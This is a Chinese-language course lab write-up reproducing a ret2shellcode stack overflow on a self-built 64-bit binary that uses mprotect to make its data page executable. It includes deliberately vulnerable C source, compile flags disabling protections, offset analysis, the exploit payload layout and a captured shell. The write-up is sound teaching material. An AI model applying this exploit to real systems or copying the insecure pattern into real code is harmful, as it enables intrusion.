# ret2shellcode（现代环境版：mprotect 修改页权限）

> 讲义《实验 2 讲解 2026》第 26～30 页。经典 i386 样本在本机不能直接复现，改用 wiki“另一个例子”的 mprotect 思路，并按相同结构在本地自建 64 位等价样本。

## 1. 为什么不用经典样本

原始样本保存在 `upstream/ret2shellcode`（9708 字节，i386，来自 CTF-wiki basic-rop）。

它的结构是：

```c
char s[100];
gets(s);                  // 栈溢出
strncpy(buf2, s, 100);    // 把输入抄到 .bss 的 buf2 (0x0804a080)
```

讲义页 29 的做法是把 shellcode 放在 `buf2`，再把 `main` 的返回地址改成 `0x0804a080`。这个做法成立的前提是 `buf2` 所在页可执行。

本机实测结果：

| 区域 | 权限 | 说明 |
| --- | --- | --- |
| `0x0804a000–0x0804b000`（`.bss`，含 `buf2`） | `rw-p` | 不可执行 |
| `[stack]` | `rwxp` | 可执行（`GNU_STACK` 为 `RWE`） |

按讲义脚本运行时进程收到 `SIGSEGV`（`screenshots/ret2shellcode_01_classic_fail.png`）。原因不是偏移算错（偏移与讲义一致，是 `0x70`），而是 22.04 内核按 ELF 段权限做 NX，`.bss` 只有读写权限；讲义页 27 的 `checksec` 显示 `NX disabled`，那是老内核/未强制 NX 的环境。

wiki 的“另一个例子”正是为此准备的：程序自己在运行时调用 `mprotect()`，把 `buf2` 所在页改成 RWX。该页的样本下载已失效，因此按相同结构自建 64 位样本，源码与编译命令一并提交。

## 2. 自建样本

源码见 `ret2shellcode.c`，核心是：

```c
char buf2[0x100];

mprotect((void *)((uintptr_t)buf2 & ~0xfffUL), 0x1000,
         PROT_READ | PROT_WRITE | PROT_EXEC);   // 让 buf2 所在页变成 rwx
gets(buf);                                      // 栈溢出
strncpy(buf2, buf, 0x100);                      // shellcode 抄进 buf2
```

编译：

```bash
gcc -m64 -g -fno-stack-protector -no-pie -z noexecstack \
    -o ret2shellcode ret2shellcode.c
```

`checksec`：

| 项目 | 结果 | 对本题的影响 |
| --- | --- | --- |
| Arch | amd64-64-little | 64 位，函数参数走寄存器 |
| RELRO | Partial RELRO | 与本题无关 |
| Stack | No canary found | 可一路写到返回地址 |
| NX | NX enabled | 数据段本身不可执行，可执行权限完全由 `mprotect` 赋予 |
| PIE | No PIE (0x400000) | `buf2` 地址固定，可直接写常量 |
| SHSTK / IBT | Enabled | 只是 ELF 标记，本机未实际强制（下面的 ret 劫持成功） |
| Stripped / Debuginfo | No / Yes | 函数名、行号都在，便于对照源码 |

`readelf -lW` 的四个 `LOAD` 分别是 `R`、`R E`、`R`、`RW`，没有任何 RWX 段；`GNU_STACK` 是 `RW`。也就是说：二进制文件本身没有可执行数据区，必须靠运行时 `mprotect`。

## 3. 漏洞与偏移

`main` 的关键指令（`objdump -d -M intel`）：

```asm
401210: lea    rax,[rip+0x2e69]        # 404080 <buf2>
401217: and    rax,0xfffffffffffff000  # 页对齐 -> 0x404000
40121d: mov    edx,0x7
401222: mov    esi,0x1000
401227: mov    rdi,rax
40122a: call   mprotect@plt
40122f: lea    rax,[rbp-0x100]         # buf
40123e: call   gets@plt
...
401252: lea    rax,[rip+0x2e27]        # 404080 <buf2>
40125c: call   strncpy@plt
```

栈帧：`buf = rbp-0x100`，保存的 `rbp` 占 8 字节，返回地址在 `buf+0x108`。

用 `cyclic` 实测确认：

- 输入 300 字节模式串，gdb 在 `ret`（`0x401276`）处读到 `[rsp] = 0x6361617263616171`；
- `cyclic -l 0x6361617263616171` 返回 **264 = 0x108**。

## 4. 运行时权限验证

`mprotect` 的参数：`rdi=0x404000`、`rsi=0x1000`、`rdx=0x7`（RWX）。

gdb 在 `mprotect` 返回后（`0x40122f`）查看 `/proc/pid/maps`：

```
0x403000 0x404000 r--p  ret2shellcode
0x404000 0x405000 rwxp  ret2shellcode   <- mprotect 之后
```

调用前这一页是 `rw-p`，调用后变成 `rwxp`，这是本题能执行 shellcode 的直接证据。

在 `ret`（`0x401276`）处读到 `rsp=0x7fffffffe2a8`、`[rsp]=0x404080`，并对 `0x404080` 反汇编，首条是 `push 0x68`，说明 `strncpy` 已把 shellcode 抄进 `buf2`。

## 5. 利用脚本

`exploit.py` 的关键参数：

```python
BUF2   = 0x404080
OFFSET = 0x108
payload = shellcode.ljust(OFFSET, b'A') + p64(BUF2)
```

几个约束：

- `shellcode` 用 pwntools 的 `shellcraft.sh()`（amd64），48 字节，无 `0x0a`、无 `0x00`；`strncpy` 只复制前 `0x100` 字节，必须小于这个长度。
- `gets` 以换行结束，所以 shellcode 里不能出现 `0x0a`。
- 跳到 `buf2` 执行，不涉及栈地址，ASLR 开不开都不影响。

实跑结果：

```
[+] Starting local process './ret2shellcode': pid ...
[*] Switching to interactive mode
bye bye ~
$ echo PWNED; id; pwd
PWNED
uid=1000(jyl1st) gid=1000(jyl1st) groups=...
/mnt/e/课程/软件安全与网络/软件安全与网络第二次作业/software-security-ex2a/labs/classroom/ret2shellcode
```

## 6. 结论与局限

- 与经典 ret2shellcode 的本质差别在“可执行权限从哪来”：经典版靠链接器直接给数据段 RWX，本版靠程序运行时 `mprotect`。现代 NX 系统上后者才是可复现的做法。
- 因为 `buf2` 在 No PIE 的 `.bss`，地址固定，且 shellcode 也放在 `buf2`，整条链不依赖栈地址，ASLR 不影响结果。
- 样本是按相同结构自建的等价物，不是 wiki 原二进制（原下载链接失效），这一点以本节记录为准。
- 本机 `SHSTK/IBT` 只体现为 ELF 标记，ret 劫持可以成功；若换到真正启用 CET shadow stack 的机器，这类返回地址覆盖可能被拦下。

## 7. 截图

只保留运行时结果，源码、反汇编、脚本内容直接以文本形式写在上面各节。截图位于 `screenshots/`：

| 文件 | 内容 |
| --- | --- |
| `ret2shellcode_01_classic_fail.png` | 经典 i386 样本按讲义方法 ret 到 `buf2` 后收到 `SIGSEGV` |
| `ret2shellcode_02_compile_checksec.png` | 编译命令与 `checksec` 结果（amd64、NX enabled、No PIE） |
| `ret2shellcode_03_mprotect_maps.png` | gdb 对比 `mprotect` 前后 `0x404000` 页权限：`rw-p` → `rwxp` |
| `ret2shellcode_04_offset_cyclic.png` | `cyclic` 崩溃值与 `pwn cyclic -l` 得 264（`0x108`） |
| `ret2shellcode_05_shell.png` | 利用成功后的 shell：`id`、`whoami`、`pwd`、`ls` |
| `ret2shellcode_06_buf2_code.png` | `ret` 时 `[rsp]=0x404080`，`buf2` 处已是 shellcode 指令 |

演示录屏按提交要求在提交前统一录制。
